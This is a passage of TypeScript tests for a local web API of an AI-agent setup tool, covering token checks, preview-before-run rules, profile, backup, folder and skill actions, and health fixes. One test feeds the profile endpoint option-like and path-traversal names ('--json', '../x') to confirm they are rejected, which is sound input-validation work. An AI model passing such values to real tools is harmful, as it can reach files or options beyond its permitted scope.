    const checked = await ask("/api/update-check");
    assert.equal(checked.status, 200);
    assert.deepEqual(await checked.json(), { install: "clone", have, latest, newer: true, why: null });
    assert.ok(gitCalls().some((a) => a.join(" ") === "git ls-remote origin HEAD"), JSON.stringify(gitCalls()));
    assert.equal((await fetch(`${origin}/api/update-check`)).status, 403, "no token, no check");
  } finally {
    stop();
  }
});

test("/api/profile and /api/backups are profile show and backup list, and refuse any other name", async () => {
  const r = await call("/api/profile?name=minimal");
  assert.deepEqual([r.status, r.headers["content-type"]], [200, "application/json"]);
  assert.deepEqual(JSON.parse(r.body), await cliJson("profile", "show", "minimal", "--json"));
  for (const q of ["", "?name=", "?name=--json", "?name=../x", "?name=Bad%20Name"]) assert.equal((await call(`/api/profile${q}`)).status, 400, q);
  assert.equal((await call("/api/profile?name=nope")).status, 404);
  const backups = await call("/api/backups");
  assert.equal(backups.status, 200);
  assert.deepEqual(JSON.parse(backups.body), await cliJson("backup", "list", "--json"));
  for (const path of ["/api/profile?name=minimal", "/api/backups"]) assert.equal((await call(path, { token: null })).status, 403, path);
});

test("a custom folder is added, followed and removed from the page, each after its preview", async () => {
  const { home, ask, stop } = await serveWithFakes();
  try {
    const dir = join(home, "second");
    const list = async () => (await (await ask("/api/folders")).json()) as FolderListed[];
    const act = async (body: object) => {
      assert.equal((await ask("/api/action", body)).status, 409, "it ran without a preview");
      const preview = await ask("/api/preview", body);
      assert.equal(preview.status, 200, await preview.clone().text());
      const run = await (await ask("/api/action", body)).text();
      assert.equal(JSON.parse(run.trim().split("\n").at(-1)!).exit, 0, run);
    };
    assert.deepEqual(await list(), []);
    await act({ action: "profile-new", name: "spare" });
    await act({ action: "folder-add", dir, profile: "spare", agent: "claude", with: ["own"], follow: true });
    assert.deepEqual(await list(), [{ path: dir, pathDisplay: "~/second", profile: "spare", agent: "claude", follow: true, with: ["own"], state: "upToDate" }]);
    await act({ action: "folder-follow", dir, on: false });
    // The same folder again: what it holds changes, its layout and path stay.
    await act({ action: "folder-add", dir, profile: "spare", with: [] });
    assert.deepEqual(await list(), [{ path: dir, pathDisplay: "~/second", profile: "spare", agent: "claude", state: "upToDate" }]);
    await act({ action: "folder-remove", dir });
    assert.deepEqual(await list(), []);
    const refused = await ask("/api/preview", { action: "folder-add", dir: join(home, ".claude"), profile: "spare", agent: "claude", with: [] });
    assert.equal(refused.status, 400, "hashstack already sets that one up");
  } finally {
    stop();
  }
});

test("try with single refs previews then runs", async () => {
  const { home, log, ask, stop } = await serveWithFakes();
  try {
    const project = join(home, "work", "demo");
    mkdirSync(project, { recursive: true });
    // As the page sends it: two refs from one category, no preset.
    const body = { action: "try", category: "coding", picks: ["dzhng-skills:write-spec", "dzhng-skills:review"], project };
    assert.equal((await ask("/api/action", body)).status, 409, "it ran without a preview");
    const preview = await ask("/api/preview", body);
    const shown = (await preview.json()) as Steps;
    assert.equal(preview.status, 200);
    assert.equal(shown.steps.length, 1);
    assert.ok(shown.steps[0].text.startsWith("Install write-spec, review from ") && shown.steps[0].text.endsWith(` into ${project}`), shown.steps[0].text);
    assert.ok(!existsSync(log), "the preview ran a program");
    const run = await (await ask("/api/action", body)).text();
    assert.equal(JSON.parse(run.trim().split("\n").at(-1)!).exit, 0, run);
    for (const name of ["write-spec", "review"]) assert.ok(existsSync(join(project, ".agents", "skills", name, "SKILL.md")), `${name} isn't in the project`);
    assert.ok(!existsSync(join(home, ".agents", "skills")), "a global skill was installed");
  } finally {
    stop();
  }
});

test("projects-remove previews then runs", async () => {
  const dir = join(HOME, "work", "leaving");
  mkdirSync(dir, { recursive: true });
  const add = await act({ action: "projects-add", dir });
  assert.equal(JSON.parse(add.body.trim().split("\n").at(-1)!).exit, 0, add.body);
  assert.ok(config().projects.includes(dir));
  const body = { action: "projects-remove", dir };
  assert.equal((await call("/api/action", { method: "POST", body })).status, 409, "it ran without a preview");
  const run = await act(body);
  assert.equal(JSON.parse(run.body.trim().split("\n").at(-1)!).exit, 0, run.body);
  assert.ok(!config().projects.includes(dir));
  assert.ok(existsSync(dir), "the folder itself stays");
});

// ---------------------------------------------------------------- /api/health and Home's fixes (W1b, B07a-2)
// Last in the file: the fix writes rule files into this HOME.
type HealthReply = { checkedAt: string; attention: { key: string; fix: { action: string; body: Record<string, unknown> } | { docs: string } | null }[] };
const health = async (): Promise<HealthReply> => {
  const r = await call("/api/health");
  assert.equal(r.status, 200, r.body);
  assert.match(String(r.headers["content-type"]), /^application\/json/);
  return JSON.parse(r.body);
};

test("/api/health is the CLI's health --json", async () => {
  const { checkedAt, ...served } = await health();
  const { checkedAt: _, ...cli } = (await cliJson("health", "--json")) as HealthReply;
  assert.ok(!Number.isNaN(Date.parse(checkedAt)));
  assert.deepEqual(served, cli);
  assert.equal((await call("/api/health", { token: null })).status, 403);
});

test("Home's fix runs only after its preview", async () => {
  // Claude's folder without a rules file (an earlier test may have set it up): its rules aren't set up, and the item's fix sets them up.
  mkdirSync(join(HOME, ".claude"), { recursive: true });
  rmSync(join(HOME, ".claude", "CLAUDE.md"), { force: true });
  const item = (await health()).attention.find((a) => a.key === "rulesNotSetUp:claude");
  assert.ok(item?.fix && "action" in item.fix, "Claude's rules item carries an action fix");
  // The page sends the fix as an action body: its action and its body, nothing else.
  const body = { action: item.fix.action, ...item.fix.body };
  assert.equal((await call("/api/action", { method: "POST", body })).status, 409, "the fix ran without a preview");
  assert.ok(!existsSync(join(HOME, ".claude", "CLAUDE.md")), "nothing ran");
  const run = await act(body);
  assert.equal(JSON.parse(run.body.trim().split("\n").at(-1)!).exit, 0, run.body);
  assert.ok(!(await health()).attention.some((a) => a.key === "rulesNotSetUp:claude"), "the fixed item is gone");
});
